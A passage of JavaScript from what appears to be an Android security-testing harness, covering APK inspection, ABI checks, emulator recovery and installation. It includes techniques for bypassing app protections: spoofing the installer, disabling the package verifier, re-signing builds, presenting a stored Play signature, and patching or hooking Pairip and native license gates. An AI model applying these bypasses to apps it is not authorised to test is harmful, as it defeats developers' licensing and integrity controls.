  return true;
}

async function apkSigningCertificateBase64(apkPath) {
  // The runner re-signs packages with its lab key. Keep the original
  // certificate so the Play-requirements hook can present the Play signature
  // to apps that compare PackageInfo signatures against a hardcoded value.
  try {
    const result = await run(["keytool", "-printcert", "-jarfile", apkPath], { timeoutMs: 30000, maxOutput: 30000 });
    const text = `${result.stdout || ""}\n${result.stderr || ""}`;
    const pem = (text.match(/-----BEGIN CERTIFICATE-----[\s\S]+?-----END CERTIFICATE-----/) || [])[0];
    if (pem) return new crypto.X509Certificate(pem).raw.toString("base64");
  } catch { /* v2-only APKs have no v1 certificate for keytool */ }
  return null;
}

async function apkNativeAbis(file, filename) {
  const extension = path.extname(filename || file).toLowerCase();
  const temp = fs.mkdtempSync(path.join(os.tmpdir(), "android-abis-"));
  try {
    const apks = [".xapk", ".apks", ".apkm", ".zip"].includes(extension)
      ? await extractApks(file, temp)
      : [file];
    const abis = new Set();
    for (const apk of apks) {
      const listing = await run(["unzip", "-l", apk], { timeoutMs: 30000, maxOutput: 30000 });
      for (const line of String(listing.stdout || "").split(/\r?\n/)) {
        const match = line.match(/lib\/([^/]+)\//);
        if (match) abis.add(match[1]);
      }
    }
    return [...abis];
  } finally {
    fs.rmSync(temp, { recursive: true, force: true });
  }
}

async function packageUsesPairip(file, filename) {
  // Pairip stores its classes in the dex of the uploaded build. Search the dex
  // payloads for the package prefix; used to prepend pairipfix.js to every
  // frida module chain so each fresh spawn passes the license check.
  const extension = path.extname(filename || file).toLowerCase();
  const temp = fs.mkdtempSync(path.join(os.tmpdir(), "android-pairip-"));
  try {
    const apks = [".xapk", ".apks", ".apkm", ".zip"].includes(extension)
      ? await extractApks(file, temp)
      : [file];
    for (const apk of apks) {
      const result = await run(
        ["sh", "-c", `unzip -p '${apk}' 'classes*.dex' 2>/dev/null | grep -a -m1 -q 'com/pairip/'`],
        { timeoutMs: 60000, maxOutput: 2000 },
      ).catch(() => ({ code: 1 }));
      if (result.code === 0) return true;
    }
    return false;
  } finally {
    fs.rmSync(temp, { recursive: true, force: true });
  }
}

async function apkPackageName(file) {
  const result = await run([androidBuildTool("aapt"), "dump", "badging", file], { timeoutMs: 30000, maxOutput: 20000 }).catch(() => null);
  return String(result?.stdout || "").match(/package: name='([^']+)'/)?.[1] || "";
}

async function uninstallConflictingPackage(packageName) {
  if (!packageName) return false;
  log(`uninstalling ${packageName}: installed signature differs from the uploaded build`);
  const result = await adb(["uninstall", packageName], { timeoutMs: 60000, maxOutput: 8000 }).catch(() => null);
  return Boolean(result && result.code === 0 && /Success/i.test(`${result.stdout || ""}\n${result.stderr || ""}`));
}

const AUTO_EXTRACT_RES_ID = 0x010104EA;

function axmlBoolean(data, resId = AUTO_EXTRACT_RES_ID) {
  const buf = Buffer.isBuffer(data) ? data : Buffer.from(data);
  if (buf.length < 8 || buf.readUInt16LE(0) !== 0x0003) return null;
  const end = Math.min(buf.readUInt32LE(4), buf.length);
  let resMap = [];
  let offset = buf.readUInt16LE(2);
  while (offset + 8 <= end) {
    const type = buf.readUInt16LE(offset);
    const header = buf.readUInt16LE(offset + 2);
    const size = buf.readUInt32LE(offset + 4);
    if (size < 8) break;
    const chunkEnd = Math.min(offset + size, end);
    if (type === 0x0180) {
      const count = (chunkEnd - (offset + header)) >> 2;
      resMap = [];
      for (let index = 0; index < count; index += 1) resMap.push(buf.readUInt32LE(offset + header + index * 4));
    } else if (type === 0x0102) {
      const ext = offset + header;
      if (ext + 20 <= chunkEnd) {
        const attrStart = buf.readUInt16LE(ext + 8);
        const attrSize = buf.readUInt16LE(ext + 10);
        const attrCount = buf.readUInt16LE(ext + 12);
        for (let index = 0; index < attrCount; index += 1) {
          const attr = ext + attrStart + index * attrSize;
          if (attr + 20 > chunkEnd) break;
          const name = buf.readUInt32LE(attr + 4);
          if ((resMap[name] || 0) === resId) {
            const dataType = buf.readUInt8(attr + 15);
            const value = buf.readUInt32LE(attr + 16);
            return dataType === 0x12 ? value !== 0 : Boolean(value);
          }
        }
      }
    }
    offset = chunkEnd;
  }
  return null;
}

function patchAxmlBoolean(data, resId = AUTO_EXTRACT_RES_ID, value = true) {
  const buf = Buffer.from(data);
  if (buf.length < 8 || buf.readUInt16LE(0) !== 0x0003) throw new Error("not a compiled XML document");
  const end = Math.min(buf.readUInt32LE(4), buf.length);
  let resMap = [];
  let offset = buf.readUInt16LE(2);
  let patched = false;
  while (offset + 8 <= end) {
    const type = buf.readUInt16LE(offset);
    const header = buf.readUInt16LE(offset + 2);
    const size = buf.readUInt32LE(offset + 4);
    if (size < 8) break;
    const chunkEnd = Math.min(offset + size, end);
    if (type === 0x0180) {
      const count = (chunkEnd - (offset + header)) >> 2;
      resMap = [];
      for (let index = 0; index < count; index += 1) resMap.push(buf.readUInt32LE(offset + header + index * 4));
    } else if (type === 0x0102) {
      const ext = offset + header;
      if (ext + 20 <= chunkEnd) {
        const attrStart = buf.readUInt16LE(ext + 8);
        const attrSize = buf.readUInt16LE(ext + 10);
        const attrCount = buf.readUInt16LE(ext + 12);
        for (let index = 0; index < attrCount; index += 1) {
          const attr = ext + attrStart + index * attrSize;
          if (attr + 20 > chunkEnd) break;
          const name = buf.readUInt32LE(attr + 4);
          if ((resMap[name] || 0) === resId) {
            buf.writeUInt8(0x12, attr + 15);
            buf.writeUInt32LE(value ? 0xFFFFFFFF : 0, attr + 16);
            patched = true;
          }
        }
      }
    }
    offset = chunkEnd;
  }
  if (!patched) throw new Error("extractNativeLibs attribute not found");
  return buf;
}

async function prepareAutoExtract(apks, tempRoot) {
  if (process.env.ANDROID_AUTO_EXTRACT_LIBS === "0") return null;
  const base = pickBaseApk(apks);
  if (!base) return null;
  const work = path.join(tempRoot, "auto-extract");
  fs.mkdirSync(work, { recursive: true });
  const manifestPath = path.join(work, "AndroidManifest.xml");
  const extracted = await run(["sh", "-c", `unzip -p '${base}' AndroidManifest.xml > '${manifestPath}'`], { timeoutMs: 30000, maxOutput: 2000 });
  if (extracted.code !== 0 || !fs.existsSync(manifestPath)) return null;
  const manifest = fs.readFileSync(manifestPath);
  let current = null;
  try { current = axmlBoolean(manifest); } catch { return null; }
  if (current !== false) return null;
  log("auto-extract: patching extractNativeLibs in", path.basename(base));
  recordSuiteEvent("info", `Auto-extract: patching extractNativeLibs for ${path.basename(base)}.`);
  let patched;
  try { patched = patchAxmlBoolean(manifest, AUTO_EXTRACT_RES_ID, true); } catch (error) {
    recordSuiteEvent("warn", `Auto-extract: manifest patch failed (${String(error)}).`);
    return null;
  }
  fs.writeFileSync(manifestPath, patched);
  const baseName = path.basename(base);
  const patchedBase = path.join(work, baseName);
  fs.copyFileSync(base, patchedBase);
  await run(["sh", "-c", `zip -q -d '${patchedBase}' AndroidManifest.xml`], { timeoutMs: 30000, maxOutput: 2000 });
  const added = await run(["sh", "-c", `cd '${work}' && zip -q '${baseName}' AndroidManifest.xml`], { timeoutMs: 30000, maxOutput: 2000 });
  if (added.code !== 0) {
    recordSuiteEvent("warn", `Auto-extract: repacking the manifest failed (${String(added.stderr || "").slice(0, 160)}).`);
    return null;
  }

  const keystore = path.join(os.tmpdir(), "auto-extract-debug.keystore");
  if (!fs.existsSync(keystore)) {
    const key = await run([
      "keytool", "-genkeypair", "-noprompt",
      "-keystore", keystore, "-storepass", "android", "-keypass", "android",
      "-alias", "androiddebugkey", "-keyalg", "RSA", "-keysize", "2048",
      "-validity", "10000", "-dname", "CN=Android Debug,O=Android,C=US",
    ], { timeoutMs: 60000, maxOutput: 8000 });
    if (key.code !== 0) return null;
  }

  const alignedDir = path.join(work, "aligned");
  const signedDir = path.join(work, "signed");
  fs.mkdirSync(alignedDir, { recursive: true });
  fs.mkdirSync(signedDir, { recursive: true });
  const signed = [];
  for (const apk of apks) {
    const source = path.basename(apk) === baseName ? patchedBase : apk;
    const aligned = path.join(alignedDir, path.basename(apk));
    const out = path.join(signedDir, path.basename(apk));
    const align = await run(["zipalign", "-p", "-f", "4", source, aligned], { timeoutMs: 60000, maxOutput: 8000 });
    if (align.code !== 0) {
      recordSuiteEvent("warn", `Auto-extract: zipalign failed for ${path.basename(apk)} (${String(align.stderr || "").slice(0, 160)}).`);
      return null;
    }
    const sign = await run([
      "apksigner", "sign", "--ks", keystore,
      "--ks-pass", "pass:android", "--key-pass", "pass:android",
      "--out", out, aligned,
    ], { timeoutMs: 120000, maxOutput: 8000 });
    if (sign.code !== 0) {
      recordSuiteEvent("warn", `Auto-extract: apksigner failed for ${path.basename(apk)} (${String(sign.stderr || sign.stdout || "").slice(0, 240)}).`);
      return null;
    }
    signed.push(out);
  }
  const packageName = await apkPackageName(patchedBase).catch(() => null);
  recordSuiteEvent("info", `Auto-extract: patched extractNativeLibs=true and re-signed ${signed.length} split(s)${packageName ? ` for ${packageName}` : ""}.`);
  return { apks: signed, packageName, manifestPatched: true, resigned: signed.length };
}

async function apkMinSdk(file, filename) {
  const extension = path.extname(filename || file).toLowerCase();
  const temp = fs.mkdtempSync(path.join(os.tmpdir(), "android-minsdk-"));
  try {
    const apks = [".xapk", ".apks", ".apkm", ".zip"].includes(extension)
      ? await extractApks(file, temp)
      : [file];
    let minSdk = 0;
    for (const apk of apks) {
      const result = await run([androidBuildTool("aapt"), "dump", "badging", apk], { timeoutMs: 30000, maxOutput: 20000 });
      const match = String(result.stdout || "").match(/sdkVersion:'(\d+)'/);
      if (match) minSdk = Math.max(minSdk, Number(match[1]) || 0);
    }
    return minSdk;
  } catch {
    return 0;
  } finally {
    fs.rmSync(temp, { recursive: true, force: true });
  }
}

async function emulatorCompatibility(file, filename, nativeAbis = []) {
  const arm64 = nativeAbis.includes("arm64-v8a");
  const arm32 = nativeAbis.some((abi) => ["armeabi-v7a", "armeabi"].includes(abi));
  const x86 = nativeAbis.some((abi) => abi.startsWith("x86"));
  const device = await deviceAbiState();

  // ARM64-only package: the emulator must be a real arm64 guest, or an x86
  // guest with a working 64-bit ARM translator. Advertising arm64-v8a in
  // abilist is not enough: the app installs, then SoLoader dies with
  // "couldn't find DSO to load: libreactnative.so".
  if (arm64 && !x86 && device.known) {
    const advertised = device.abis.includes("arm64-v8a");
    let executable = advertised;
    if (advertised && device.x86Guest) {
      const translator = await hasArmTranslator();
      executable = Boolean(device.isaArm64 && device.bridge && device.bridgeExec !== "0")
        && translator !== false;
    }
    if (!executable) {
      const stateText = `abilist=${device.abis.join(",") || "unknown"}, ro.dalvik.vm.isa.arm64='${device.isaArm64}', ro.dalvik.vm.native.bridge='${device.bridge}', ro.enable.native.bridge.exec='${device.bridgeExec}'`;
      return {
        ok: false,
        minSdk: 0,
        reason: advertised
          ? `Package ships ARM64 native libraries (${nativeAbis.join(", ")}), but this x86_64 emulator advertises arm64-v8a without a working 64-bit ARM translator (${stateText}). It installs, then fails to load native libraries such as libreactnative.so. Use an arm64-v8a emulator running under full CPU emulation, or an external ARM64 device.`
          : `Package ships ARM64 native libraries (${nativeAbis.join(", ")}) and the device reports no arm64-v8a support (${stateText}). Use an arm64-v8a emulator or an external ARM64 device.`,
      };
    }
  }

  // ARM32-only package (the original 32-bit fallback path).
  if (arm32 && !arm64 && !x86 && device.known) {
    const advertised = device.abis.some((abi) => ["armeabi-v7a", "armeabi"].includes(abi));
    let executable = advertised && !device.x86Guest;
    if (advertised && device.x86Guest) {
      const bridgeConfigured = Boolean(device.isaArm && device.bridge && device.bridgeExec !== "0");
      executable = bridgeConfigured || (await hasArmTranslator()) === true;
    }
    if (!executable) {
      return {
        ok: false,
        minSdk: 0,
        reason: `Package ships 32-bit ARM native libraries (${nativeAbis.join(", ")}) and the device cannot execute them (abilist=${device.abis.join(",") || "unknown"}). Upload a build with x86/x86_64 libraries or use an ARM device.`,
      };
    }
    const minSdk = await apkMinSdk(file, filename);
    const blocked = arm32FallbackBlockReason(nativeAbis, minSdk);
    if (blocked) {
      return { ok: false, minSdk, reason: blocked };
    }
    return { ok: true, minSdk };
  }

  return { ok: true, minSdk: 0 };
}

async function packageManagerReady() {
  const modern = await adb(["shell", "cmd", "package", "path", "android"], { timeoutMs: 15000 }).catch(() => null);
  if (modern && modern.code === 0 && /package:/.test(modern.stdout)) return true;
  const legacy = await adb(["shell", "pm", "path", "android"], { timeoutMs: 15000 }).catch(() => null);
  return Boolean(legacy && legacy.code === 0 && /package:/.test(legacy.stdout));
}

async function ensurePackageManager() {
  if (await packageManagerReady()) return true;
  for (let index = 0; index < 8; index += 1) {
    await sleep(2000);
    if (await packageManagerReady()) return true;
  }
  return false;
}

async function systemProvidersReady() {
  const packages = await adb(["shell", "pm", "list", "packages", "android"], { timeoutMs: 15000 }).catch(() => null);
  if (!packages || packages.code !== 0) return false;
  const settings = await adb(["shell", "settings", "get", "global", "device_provisioned"], { timeoutMs: 15000 }).catch(() => null);
  if (!settings || settings.code !== 0) return false;
  // install-create resolves the install volume through StorageManager. A
  // restored snapshot can expose the package manager before the storage
  // service exists, producing a NullPointerException in getVolumes().
  const volumes = await adb(["shell", "sm", "list-volumes", "all"], { timeoutMs: 15000 }).catch(() => null);
  return Boolean(volumes && volumes.code === 0 && /mounted/i.test(String(volumes.stdout || "")));
}

// `sys.boot_completed` can flip before the settings/content providers are
// installed. Installing an APK at that point fails with "Cannot access system
// provider: 'settings' before system providers are installed".
async function ensureSystemProviders() {
  if (await systemProvidersReady()) return true;
  for (let index = 0; index < 30; index += 1) {
    await sleep(2000);
    if (await systemProvidersReady()) return true;
  }
  return false;
}

async function recoverEmulatorForInstall() {
  if (state.external) {
    log("package manager unavailable on external device; it will not be restarted");
    return false;
  }
  log("package/storage services unavailable; cold-booting emulator");
  const prefer32 = state.avd === AVD_NAME_32;
  await stopEmulator("package/storage services unavailable");
  // Restore is what exposes the half-initialized snapshot. Force a cold boot.
  await ensureEmulator({ prefer32, restoreSnapshot: false });
  if (await ensureSystemProviders()) return ensurePackageManager();
  // The snapshot itself is broken. Drop it and try once more from a cold boot.
  log("system providers still unavailable; removing snapshot and cold-booting again");
  removeEmulatorSnapshot(state.avd);
  await stopEmulator("broken system providers");
  await ensureEmulator({ prefer32, restoreSnapshot: false });
  return ensureSystemProviders() && await ensurePackageManager();
}

async function adbInstall(args, options) {
  const text = (result) => `${result.stdout || ""}\n${result.stderr || ""}`;
  const packageServiceError = (result) => /Can't find service: package|cmd: Can't find service: package/i.test(text(result));
  // The emulator package manager occasionally throws a NullPointerException
  // during a session commit after a snapshot restore. Recover and retry once.
  const transportError = (result) => /failed to finalize session|Failure calling service package|Broken pipe|INSTALL_FAILED_ABORTED|java\.lang\.NullPointerException/i.test(text(result));
  const systemProviderError = (result) => /Cannot access system provider|before system providers are installed|StorageManager|getVolumes\(\)|InstallLocationUtils/i.test(text(result));
  let result = await adb(args, options);
  if (systemProviderError(result)) {
    log("system providers were not ready for install; waiting and retrying");
    if (await ensureSystemProviders()) result = await adb(args, options);
  }
  if (packageServiceError(result)) {
    if (await ensurePackageManager()) {
      result = await adb(args, options);
    }
    if (packageServiceError(result) && await recoverEmulatorForInstall()) {
      result = await adb(args, options);
    }
  } else if (transportError(result)) {
    // A package-service crash or emulator transport reset can abort an install
    // after the APK was streamed. Recover once and retry instead of failing
    // every remaining module with "runner unreachable".
    log("package install transport failed; recovering emulator and retrying once");
    if (await recoverEmulatorForInstall()) {
      result = await adb(args, options);
    }
  }
  return result;
}

async function installedPackagePath(packageName) {
  if (!packageName) return null;
  const result = await adb(["shell", "pm", "path", packageName], { timeoutMs: 20000 }).catch(() => null);
  const text = String(result?.stdout || "").trim();
  return result?.code === 0 && /package:/.test(text) ? text : null;
}

async function installedExtractNativeLibs(packageName) {
  if (!packageName) return null;
  const result = await adb(["shell", "dumpsys", "package", packageName], { timeoutMs: 20000, maxOutput: 256 * 1024 }).catch(() => null);
  const match = String(result?.stdout || "").match(/extractNativeLibs=(\w+)/);
  return match ? match[1] === "true" : null;
}

async function currentPackagePid(packageName) {
  if (!packageName) return "";
  const result = await adb(["shell", "pidof", packageName], { timeoutMs: 10000 }).catch(() => null);
  return result && result.code === 0 ? String(result.stdout || "").trim() : "";
}


async function grantInstallAppOps(packageName) {
  if (!packageName) return;
  await adb(["shell", "appops", "set", packageName, "REQUEST_INSTALL_PACKAGES", "allow"], { timeoutMs: 15000 }).catch(() => null);
  await adb(["shell", "settings", "put", "global", "verifier_verify_adb_installs", "0"], { timeoutMs: 15000 }).catch(() => null);
  await adb(["shell", "settings", "put", "global", "package_verifier_enable", "0"], { timeoutMs: 15000 }).catch(() => null);
}

async function probeArm64Execution(packageName, nativeAbis = []) {
  // Props can advertise a working arm64 bridge while the x86_64 linker still
  // rejects ARM64 DSOs (EM_AARCH64 vs EM_X86_64). The only reliable signal is
  // a real launch: watch the crash buffer for the JNI-trampoline tombstone.
  if (!packageName) return { ok: true };
  if (!nativeAbis.includes("arm64-v8a")) return { ok: true };
  if (nativeAbis.some((abi) => abi.startsWith("x86"))) return { ok: true };
  const device = await deviceAbiState();
  if (!device.known || !device.x86Guest) return { ok: true };

  log("arm64 execution probe: launching", packageName, "on", device.abis.join(","));
  await adb(["logcat", "-b", "crash", "-c"], { timeoutMs: 15000 }).catch(() => null);
  await adb(["logcat", "-c"], { timeoutMs: 15000 }).catch(() => null);
  await adb(["shell", "monkey", "-p", packageName, "-c", "android.intent.category.LAUNCHER", "1"], { timeoutMs: 30000 }).catch(() => null);

  for (let attempt = 0; attempt < 3; attempt += 1) {
    await sleep(5000);
    const result = await adb(["logcat", "-b", "crash", "-d"], { timeoutMs: 20000 }).catch(() => null);
    const text = `${result?.stdout || ""}\n${result?.stderr || ""}\n${await readRecentLogcatAll()}`;
    if (/couldn't find DSO to load|SoLoaderDSONotFoundError|libreactnative\.so/i.test(text)) {
      await adb(["shell", "am", "force-stop", packageName], { timeoutMs: 15000 }).catch(() => null);
      return {
        ok: false,
        reason: "Package is ARM64-only. extractNativeLibs=true was applied, but this x86_64 guest still cannot execute ARM64 native code: SoLoader could not find libreactnative.so after launch. Use an arm64-v8a emulator with full CPU emulation or an external ARM64 device; dynamic results on this image are not representative.",
      };
    }
    if (/Guest architecture: 'arm64'/i.test(text)
      && /(EM_AARCH64 \(183\) instead of EM_X86_64 \(62\)|artQuickGenericJniTrampoline)/i.test(text)) {
      await adb(["shell", "am", "force-stop", packageName], { timeoutMs: 15000 }).catch(() => null);
      return {
        ok: false,
        reason: `Package ships ARM64-only native code, and this x86_64 emulator cannot execute it even though it advertises arm64 support (abilist=${device.abis.join(",")}, ro.dalvik.vm.isa.arm64='${device.isaArm64}', ro.dalvik.vm.native.bridge='${device.bridge}'). The app launched as an x86_64 process with guest architecture arm64 and crashed in a JNI trampoline while loading ARM64 libraries. Use a real ARM64 device or a pure arm64 emulator; dynamic results on this image are not representative.`,
      };
    }
  }
  return { ok: true };
}

async function finalizeInstall(result, nativeAbis) {
  if (!result || !result.installedByRunner) return result;
  state.fridaSticky = null;
  const probe = await probeArm64Execution(result.packageName, nativeAbis).catch(() => ({ ok: true }));
  if (!probe.ok) {
    log("arm64 execution probe:", probe.reason);
    return { skipped: true, reason: probe.reason };
  }
  return result;
}

async function installPackage(file, filename, packageHint, { useInstalled = false, installExternal = false, stripNative = false } = {}) {
  // Record every change the harness makes to the build under test. The report
  // needs this context: re-signing, manifest patching, uninstalling, and the
  // spoofed installer all change what the dynamic findings actually describe.
  const installActions = [];
  let stripNativeNoted = false;
  const noteNativeStrip = () => {
    if (stripNativeNoted) return;
    stripNativeNoted = true;
    installActions.push("Removed incompatible native libraries from the test copy and re-signed it for emulator install so the Java/Kotlin surface could still be exercised.");
  };
  const preinstalled = (useInstalled || state.mode !== "emulator")
    && !(state.mode === "external" && installExternal);
  if (preinstalled) {
    const packageName = String(packageHint || "").trim();
    if (!packageName) {
      return { skipped: true, reason: "No Android package name is available for the already-installed app. Rerun the static APK review so the package name is known." };
    }
    const installed = await installedPackagePath(packageName);
    if (installed) {
      const device = await deviceAbiState();
      const installedAbi = await installedPrimaryCpuAbi(packageName);
      const installedExtract = await installedExtractNativeLibs(packageName);
      // The installed package is the authoritative signal: the uploaded
      // archive may be base-only, and an APK that already went through the
      // installer can report extractNativeLibs=false even though its splits
      // contain lib/arm64-v8a.
      const deviceRunsArm = device.known && device.x86Guest
        && (device.abis.includes("arm64-v8a") || Boolean(device.bridge));
      const installedIsArm = /^arm/i.test(String(installedAbi || ""));
      if (state.mode === "emulator" && deviceRunsArm && installedIsArm && installedExtract === false) {
        if (!file || !fs.existsSync(file)) {
          return {
            skipped: true,
            reason: `The installed ARM64 build of ${packageName} has extractNativeLibs=false, so its native libraries cannot load on this x86_64 guest, and the uploaded build is not available to reinstall. Upload the APKS/XAPK again or use a real ARM64 device.`,
          };
        }
        recordSuiteEvent("info", `Installed build for ${packageName} has extractNativeLibs=false; reinstalling from the uploaded build with auto-extract.`);
        log("installed build has extractNativeLibs=false; reinstalling from the uploaded build", packageName);
        installActions.push(`The installed build of ${packageName} had extractNativeLibs=false, so the harness reinstalled it from the uploaded build to let ARM64 libraries load.`);
        // Fall through to the normal install path. It patches the compiled
        // manifest, re-signs every split, and installs the full set.
      } else {
        log("using preinstalled package", packageName, state.serial);
        return {
          packageName,
          method: "preinstalled",
          installedByRunner: false,
          output: installed,
          install_actions: [`Used the package already installed on the device; the harness did not install or modify the uploaded build.`],
        };
      }
    }
    // A quickboot restore returns the device to the snapshot state, which
    // predates the app install. When the caller expects an installed app but
    // the emulator has just been reset, reinstall the uploaded build instead
    // of skipping every remaining module.
    const canReinstall = state.mode === "emulator" && file && fs.existsSync(file);
    if (!canReinstall) {
      return {
        skipped: true,
        reason: `${packageName} is not installed on ${state.serial || "the selected device"}. Install the licensed app on the device from Google Play (Play Store emulator) or from your authorized build (external device), then rerun the Android scan. The uploaded package is not installed in this mode.`,
      };
    }
    log("package missing after device reset; reinstalling the uploaded build", packageName);
    installActions.push("The app was missing after a device reset, so the harness installed the uploaded build.");
  }
  const before = await listThirdPartyPackages();
  // ABI preflight: skip ARM-only builds on an emulator that cannot execute
  // them (no matching ABI, or an advertised-but-nonfunctional ARM bridge)
  // instead of failing every dynamic module with an install/native-load error.
  let nativeAbis = [];
  if (file && fs.existsSync(file)) {
    nativeAbis = await apkNativeAbis(file, filename).catch(() => []);
    state.pairipDetected = await packageUsesPairip(file, filename).catch(() => false);
    state.armOnlyApp = nativeAbis.length > 0 && nativeAbis.every((abi) => !abi.startsWith("x86"));
    state.fridaStartupScripts = new Set(state.pairipDetected ? ["pairipfix.js"] : []);
    // Keep an armed native-gate hook across reinstall/module requests. Without
    // it a respawned app would hit the same JNI license gate again.
    if (state.nativeGateBypassScript && fs.existsSync(state.nativeGateBypassScript)) {
      state.fridaStartupScripts.add(state.nativeGateBypassScript);
    }
    state.fridaBypassLoaded = false;
    state.hookMemoryLogged = false;
    state.playCertB64 = null;
    if (state.pairipDetected) log("pairip detected; pairipfix.js will be prepended to frida module chains");
    if (nativeAbis.length) {
      const profile = nativeAbiProfile(nativeAbis);
      if (state.mode === "emulator" && profile.prefer32 && state.abiPrefer32 !== false) {
        await ensureEmulator({ prefer32: true }).catch(() => null);
      }
      const compatibility = await emulatorCompatibility(file, filename, nativeAbis).catch(() => ({ ok: true }));
      if (!compatibility.ok) {
        if (state.mode === "emulator") {
          stripNative = true;
          log("abi preflight:", compatibility.reason, "- stripping incompatible native libraries for the test copy");
          noteNativeStrip();
        } else {
          log("abi preflight:", compatibility.reason);
          return { skipped: true, reason: compatibility.reason };
        }
      } else if (stripNative) {
        noteNativeStrip();
      }
    }
  }
  const extension = path.extname(filename || file).toLowerCase();
  const finalizeInstalled = (result) => {
    if (result?.installedByRunner && !installActions.some((action) => action.startsWith("Installed the uploaded build"))) {
      installActions.push(`Installed the uploaded build with adb ${result.method}; the installer package was spoofed as ${SPOOF_INSTALLER}.`);
    }
    return finalizeInstall({ ...result, install_actions: [...new Set(installActions)] }, nativeAbis);
  };
  const tempRoot = fs.mkdtempSync(path.join(os.tmpdir(), "android-runner-"));
  try {
    if (!(await ensurePackageManager())) {
      if (!(await recoverEmulatorForInstall())) {
        return { skipped: true, reason: "Android package manager is unavailable on the emulator after a restart. The runtime environment is unhealthy; retry the scan or restart the runner." };
      }
    }
    let splitArchive = [".xapk", ".apks", ".apkm", ".zip"].includes(extension);
    if (splitArchive) {
      // A file can be named .xapk/.apks but actually be a single APK. Probe
      // the archive before choosing the split install path.
      const probe = await extractApks(file, tempRoot).catch(() => []);
      if (!probe.length) splitArchive = false;
    }
    if (!splitArchive) {
      let candidate = path.join(tempRoot, "package.apk");
      fs.copyFileSync(file, candidate);
      if (!state.playCertB64) state.playCertB64 = await apkSigningCertificateBase64(candidate).catch(() => null);
      // A single APK can still be ARM-only. Detect incompatible native ABIs
      // before install and skip with a clear reason instead of reporting a
      // failed finding for every probe.
      const listing = await run(["unzip", "-l", candidate], { timeoutMs: 30000, maxOutput: 30000 });
      const nativeAbis = [...new Set(
        String(listing.stdout || "").split(/\r?\n/)
          .map((line) => line.match(/lib\/([^/]+)\//)?.[1])
          .filter(Boolean),
      )];
      if (nativeAbis.length) {
        let supported = await deviceAbis();
        if (!nativeAbis.some((abi) => supported.includes(abi))) {
          const profile = nativeAbiProfile(nativeAbis);
          if (profile.prefer32 && state.mode === "emulator" && state.abiPrefer32 !== false) {
            await ensureEmulator({ prefer32: true });
            supported = await deviceAbis();
          }
          if (!nativeAbis.some((abi) => supported.includes(abi))) {
            if (state.mode === "emulator") {
              stripNative = true;
            } else {
              return {
                skipped: true,
                reason: `Package only contains ${nativeAbis.join(", ")} native libraries, but the available emulator images support ${supported.join(", ")}. Use an external ARM64 device or upload a build with x86_64 libraries.`,
              };
            }
          }
        }
      }
      if (stripNative) {
        const stripped = await stripNativeLibrariesFromApks([candidate], tempRoot);
        if (!stripped) {
          return { skipped: true, reason: "The package's native libraries are incompatible with this emulator and could not be removed from the test copy." };
        }
        candidate = stripped[0];
        noteNativeStrip();
        log("stripped incompatible native libraries and re-signed the test copy");
      }
      if (state.armOnlyApp && !stripNative) {
        const device = await deviceAbiState();
        if (device.known && device.x86Guest) {
          const auto = await prepareAutoExtract([candidate], tempRoot).catch(() => null);
          if (auto) {
            candidate = auto.apks[0];
            installActions.push("Patched AndroidManifest.xml: extractNativeLibs=false → true.");
            if (auto.resigned) installActions.push(`Re-signed ${auto.resigned} APK(s) with the runner's lab key.`);
            if (auto.packageName) await uninstallConflictingPackage(auto.packageName);
          }
        }
      }
      // Patch a detected native license gate in the uploaded build so the app
      // can be launched and exercised without depending on a Frida hook that
      // may lose the onCreate race or fail under ARM translation.
      const gatePatch = await patchNativeGateApk(candidate, tempRoot, state.gateHints).catch(() => null);
      if (gatePatch?.signed) {
        candidate = gatePatch.signed;
        state.nativeGatePatched = true;
        state.gateBypassed = true;
        installActions.push(`Patched the native gate before install (${gatePatch.patched.join(", ")}).`);
        recordSuiteEvent("info", `Patched native gate: ${gatePatch.patched.join(", ")}`);
        log("native gate patched", gatePatch.patched.join(", "));
      }
      const translatorPatch = await patchArm64TranslatorApks([candidate], tempRoot).catch((error) => { log("ARM64 translator patch error", String(error?.message || error)); return null; });
      if (translatorPatch?.apks?.length) {
        const summary = translatorPatch.patched.map((item) => `${item.library} (${item.count})`).join(", ");
        candidate = translatorPatch.apks[0];
        installActions.push(`Patched unsupported ARM64 translator instruction(s) in ${summary} and re-signed the APK with the runner's lab key.`);
        recordSuiteEvent("info", `ARM64 translator patch: ${summary}`);
        log("ARM64 translator patch applied", summary);
        await switchToModernEmulatorForTranslatedApp().catch(() => false);
      }
      const installCandidate = async (filePath) => {
        let installed = await adbInstall(["install", "-r", "-g", "-t", "-i", SPOOF_INSTALLER, "--bypass-low-target-sdk-block", filePath], { timeoutMs: 180000, maxOutput: 20000 });
        if (/unknown option|unrecognized option/i.test(`${installed.stdout}\n${installed.stderr}`)) {
          installed = await adbInstall(["install", "-r", "-g", "-t", "-i", SPOOF_INSTALLER, filePath], { timeoutMs: 180000, maxOutput: 20000 });
        }
        return installed;
      };
      let result = await installCandidate(candidate);
      if (result.code === 0 && /Success/i.test(result.stdout)) {
        const after = await listThirdPartyPackages();
        const added = [...after].filter((item) => !before.has(item));
        const installedName = added[0] || packageHint || null;
        await grantInstallAppOps(installedName);
        return finalizeInstalled({ packageName: installedName, method: "install", installedByRunner: true, output: result.stdout.trim() });
      }
      if (/INSTALL_FAILED_UPDATE_INCOMPATIBLE/i.test(`${result.stdout}\n${result.stderr}`)) {
        const pkg = packageHint || await apkPackageName(candidate);
        if (!(await uninstallConflictingPackage(pkg))) {
          return { error: `Existing ${pkg || "package"} has a different signature and could not be uninstalled. Use a clean device or install the matching signed build.` };
        }
        installActions.push("Uninstalled the previously installed package because its signature differed from the test build.");
        result = await installCandidate(candidate);
        if (result.code === 0 && /Success/i.test(result.stdout)) {
          await grantInstallAppOps(pkg);
          return finalizeInstalled({ packageName: pkg || packageHint || null, method: "install-replaced", installedByRunner: true, output: result.stdout.trim() });
        }
      }
      // Right after a snapshot restore the package verifier can still be
      // starting, which produces INSTALL_FAILED_VERIFICATION_FAILURE. Turn
      // verification off and retry instead of failing the finding.
      if (/INSTALL_FAILED_VERIFICATION_FAILURE|Integrity verification timed out|verification timed out/i.test(`${result.stdout}\n${result.stderr}`)) {
        log("package verifier not ready; disabling verification and retrying the install");
        await adb(["shell", "settings put global verifier_verify_adb_installs 0"], { timeoutMs: 15000 }).catch(() => null);
        await adb(["shell", "settings put global package_verifier_enable 0"], { timeoutMs: 15000 }).catch(() => null);
        await sleep(5000);
        for (let attempt = 0; attempt < 2; attempt += 1) {
          result = await adbInstall(["install", "-r", "-g", "-t", "-i", SPOOF_INSTALLER, "--bypass-low-target-sdk-block", candidate], { timeoutMs: 180000, maxOutput: 20000 });
